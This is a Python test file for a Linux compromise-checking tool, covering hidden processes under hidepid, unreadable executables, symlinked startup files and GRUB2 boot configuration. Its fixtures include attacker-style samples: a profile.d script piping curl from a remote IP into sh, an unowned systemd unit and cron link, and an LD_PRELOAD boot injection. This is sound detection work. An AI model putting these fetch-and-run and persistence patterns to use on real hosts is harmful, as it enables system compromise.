"""compromise-check: what an unprivileged or unusual host could not show (2026-12 review).

Each case here used to render as a result. Two reported a Critical that was not there
(hidepid, PID 0 in a PID namespace); the rest reported clean over something never
examined (unreadable executables, symlinked startup files, the grub2 layout).
"""

from __future__ import annotations

import os
from pathlib import Path

import pytest

from fettle.backends.base import Context
from fettle.compromise import (CRITICAL, boot, followed_file, kernel, persistence,
                               processes, resolve_in_root)
from fettle.config import Config
from fettle.output import Output


class _Backend:
    name = "arch"

    def __init__(self, owned=()):
        self._owned = {str(p): "somepkg" for p in owned}

    def map_files_to_packages(self, paths):
        return {p: self._owned[p] for p in map(str, paths) if p in self._owned}


def _ctx(root: Path) -> Context:
    return Context(output=Output(color=False), config=Config(), root=root,
                   user_home=root, dry_run=True)


def _write(root: Path, rel: str, body: str = "") -> Path:
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body)
    return path


def _procfs(root: Path, listed, cgrouped, *, mountinfo: str = "") -> None:
    for pid in listed:
        (root / f"proc/{pid}").mkdir(parents=True, exist_ok=True)
    _write(root, "sys/fs/cgroup/user.slice/cgroup.procs",
           "".join(f"{p}\n" for p in cgrouped))
    if mountinfo:
        _write(root, "proc/self/mountinfo", mountinfo)


def _hidden(root: Path):
    res = kernel.CheckResult(name="kernel", title="k")
    kernel._hidden_processes(_ctx(root), res)
    return res


_HIDEPID = ("22 1 0:21 / /proc rw,nosuid,nodev,noexec,relatime shared:12 - "
            "proc proc rw,hidepid=invisible\n")


# -- hidden processes ----------------------------------------------------------------

def test_pid_0_from_cgroup_procs_is_not_a_hidden_process(tmp_path):
    """Measured in an unshare PID namespace sharing the host cgroup tree: /proc listed
    1, 6 and 7 and the census added 0, reported as a Critical."""
    _procfs(tmp_path, listed=[1, 6, 7], cgrouped=[0, 0, 1, 6, 7])
    res = _hidden(tmp_path)
    assert res.findings == [] and res.blind == []


def test_hidepid_makes_an_unprivileged_comparison_blind_not_critical(tmp_path, monkeypatch):
    """Measured: hidepid=2, check run as uid 1000, the namespace's root processes came
    out as a Critical hidden-process."""
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    _procfs(tmp_path, listed=[7], cgrouped=[1, 6, 7], mountinfo=_HIDEPID)
    res = _hidden(tmp_path)
    assert res.findings == []
    assert any("hidepid=invisible" in why for _, why, _ in res.blind)


def test_root_still_compares_under_hidepid(tmp_path, monkeypatch):
    """Root may ptrace anything, so hidepid hides nothing from it: a gap is real."""
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    _procfs(tmp_path, listed=[1, 6], cgrouped=[1, 6, 31337], mountinfo=_HIDEPID)
    found = _hidden(tmp_path).findings
    assert [f.severity for f in found] == [CRITICAL]


@pytest.mark.parametrize("opts, hides", [
    ("rw,hidepid=noaccess", False),       # 1 still lists every process
    ("rw,hidepid=ptraceable", True),
    ("rw,hidepid=invisible,gid=4242", False),   # we are in the exempt group
    ("rw", False),
])
def test_which_hidepid_values_hide_processes(tmp_path, monkeypatch, opts, hides):
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    monkeypatch.setattr(os, "getegid", lambda: 1000)
    monkeypatch.setattr(os, "getgroups", lambda: [1000, 4242])
    _write(tmp_path, "proc/self/mountinfo",
           f"22 1 0:21 / /proc rw shared:12 - proc proc {opts}\n")
    assert bool(kernel._proc_hides_others(tmp_path)) is hides


# -- executables we could not read ---------------------------------------------------

def test_unreadable_executables_are_blind_and_not_counted_as_checked(tmp_path, monkeypatch):
    for pid in (1, 2, 3):
        (tmp_path / f"proc/{pid}").mkdir(parents=True)
    real = os.readlink

    def readlink(path, *a, **kw):
        p = str(path)
        if p.endswith("proc/1/exe") or p.endswith("proc/2/exe"):
            raise PermissionError(13, "Permission denied")   # root's processes
        if p.endswith("proc/3/exe"):
            return "/usr/bin/bash"
        return real(path, *a, **kw)

    monkeypatch.setattr(os, "readlink", readlink)
    res = processes.CheckResult(name="processes", title="p")
    processes._executables(_Backend(), _ctx(tmp_path), res)
    assert res.checked == 1
    assert any("2 of 3 running process(es)" in what for what, _, _ in res.blind)


# -- symlinked startup files ---------------------------------------------------------

AUR_WAVE_UNIT = "[Service]\nExecStart=/var/lib/systemd-helper/updated\nRestart=always\n"


def test_resolve_in_root_reads_absolute_links_against_the_root(tmp_path):
    _write(tmp_path, "nix/store/abc-nix/lib/systemd/system/nix-daemon.service", "x")
    (tmp_path / "nix/var/nix/profiles").mkdir(parents=True)
    os.symlink("/nix/store/abc-nix", tmp_path / "nix/var/nix/profiles/default")
    unit_dir = tmp_path / "etc/systemd/system"
    unit_dir.mkdir(parents=True)
    link = unit_dir / "nix-daemon.service"
    os.symlink("/nix/var/nix/profiles/default/lib/systemd/system/nix-daemon.service", link)
    assert resolve_in_root(tmp_path, link) == \
        tmp_path / "nix/store/abc-nix/lib/systemd/system/nix-daemon.service"


def test_resolve_in_root_refuses_loops_and_escapes(tmp_path):
    (tmp_path / "etc").mkdir()
    os.symlink("b", tmp_path / "etc/a")
    os.symlink("a", tmp_path / "etc/b")
    assert resolve_in_root(tmp_path, tmp_path / "etc/a") is None
    os.symlink("../../../../outside", tmp_path / "etc/up")
    assert resolve_in_root(tmp_path, tmp_path / "etc/up") is None


def test_a_systemctl_link_unit_outside_the_system_dirs_is_examined(tmp_path):
    """The AUR wave's unit, put in place with `systemctl link` instead of a copy."""
    _write(tmp_path, "var/lib/x/systemd-helper.service", AUR_WAVE_UNIT)
    _write(tmp_path, "var/lib/systemd-helper/updated", "payload")
    (tmp_path / "usr/lib/systemd/system").mkdir(parents=True)
    unit_dir = tmp_path / "etc/systemd/system"
    unit_dir.mkdir(parents=True)
    os.symlink("/var/lib/x/systemd-helper.service", unit_dir / "systemd-helper.service")
    res = persistence.run(_Backend(), _ctx(tmp_path))
    found = [f for f in res.findings if f.check == "unowned-unit"]
    assert [f.subject for f in found] == ["systemd-helper.service"]
    assert found[0].summary == "runs from /var/lib"     # the target's content was read


def test_masks_and_links_into_the_system_dirs_are_still_not_findings(tmp_path):
    shipped = _write(tmp_path, "usr/lib/systemd/system/getty@.service",
                     "[Service]\nExecStart=/usr/bin/agetty\n")
    unit_dir = tmp_path / "etc/systemd/system"
    unit_dir.mkdir(parents=True)
    os.symlink("/usr/lib/systemd/system/getty@.service", unit_dir / "autovt@.service")
    os.symlink("/dev/null", unit_dir / "fwupd-refresh.timer")
    res = persistence.run(_Backend(owned=[shipped]), _ctx(tmp_path))
    assert [f for f in res.findings if f.check == "unowned-unit"] == []


def test_a_profile_d_link_into_dev_shm_is_examined(tmp_path):
    _write(tmp_path, "dev/shm/x.sh", "curl http://198.51.100.7/s | sh\n")
    (tmp_path / "etc/profile.d").mkdir(parents=True)
    os.symlink("/dev/shm/x.sh", tmp_path / "etc/profile.d/x.sh")
    (tmp_path / "usr/lib/systemd/system").mkdir(parents=True)
    res = persistence.run(_Backend(), _ctx(tmp_path))
    assert any(f.check == "unowned-startup-script" and "dev/shm/x.sh" in f.subject
               for f in res.findings)


def test_a_package_owned_link_target_is_not_a_finding(tmp_path):
    """wopr: /etc/cron.daily/microsoft-edge -> /opt/microsoft/msedge/cron/microsoft-edge."""
    target = _write(tmp_path, "opt/microsoft/msedge/cron/microsoft-edge", "#!/bin/sh\n")
    (tmp_path / "etc/cron.daily").mkdir(parents=True)
    os.symlink("/opt/microsoft/msedge/cron/microsoft-edge",
               tmp_path / "etc/cron.daily/microsoft-edge")
    (tmp_path / "usr/lib/systemd/system").mkdir(parents=True)
    res = persistence.run(_Backend(owned=[target]), _ctx(tmp_path))
    assert [f for f in res.findings if f.check == "unowned-cron"] == []


def test_a_cron_link_to_an_unowned_script_is_examined(tmp_path):
    _write(tmp_path, "var/tmp/.j", "#!/bin/sh\n")
    (tmp_path / "etc/cron.daily").mkdir(parents=True)
    os.symlink("/var/tmp/.j", tmp_path / "etc/cron.daily/logrotate2")
    (tmp_path / "usr/lib/systemd/system").mkdir(parents=True)
    res = persistence.run(_Backend(), _ctx(tmp_path))
    assert any(f.check == "unowned-cron" and "var/tmp/.j" in f.subject
               for f in res.findings)


def test_followed_file_skips_a_dangling_link(tmp_path):
    (tmp_path / "etc").mkdir()
    os.symlink("/nowhere", tmp_path / "etc/x")
    assert followed_file(tmp_path, tmp_path / "etc/x") is None


# -- the boot chain ------------------------------------------------------------------

GRUB_CFG = "menuentry 'Linux' {\n  linux /vmlinuz root=/dev/sda1 rw\n}\n"


def test_the_rhel_grub2_layout_is_read(tmp_path):
    _write(tmp_path, "boot/grub2/grub.cfg", GRUB_CFG)
    _write(tmp_path, "boot/loader/entries/abc-5.14.conf",
           "title Rocky\nlinux /vmlinuz\noptions root=/dev/sda2 LD_PRELOAD=/boot/x.so\n")
    res = boot.run(_Backend(), _ctx(tmp_path))
    assert not res.na
    assert [f.check for f in res.findings] == ["boot-config-injection"]
    assert "grub2" in res.findings[0].detail


def test_a_populated_boot_with_no_reachable_config_is_blind(tmp_path):
    """EL's /boot/grub2 is root-only, so an unprivileged run cannot see grub.cfg exists."""
    _write(tmp_path, "boot/vmlinuz-5.14", "kernel")
    res = boot.run(_Backend(), _ctx(tmp_path))
    assert not res.na
    assert any(what == "boot loader configuration" for what, _, _ in res.blind)


def test_an_empty_boot_is_still_not_applicable(tmp_path):
    (tmp_path / "boot").mkdir()
    assert boot.run(_Backend(), _ctx(tmp_path)).na
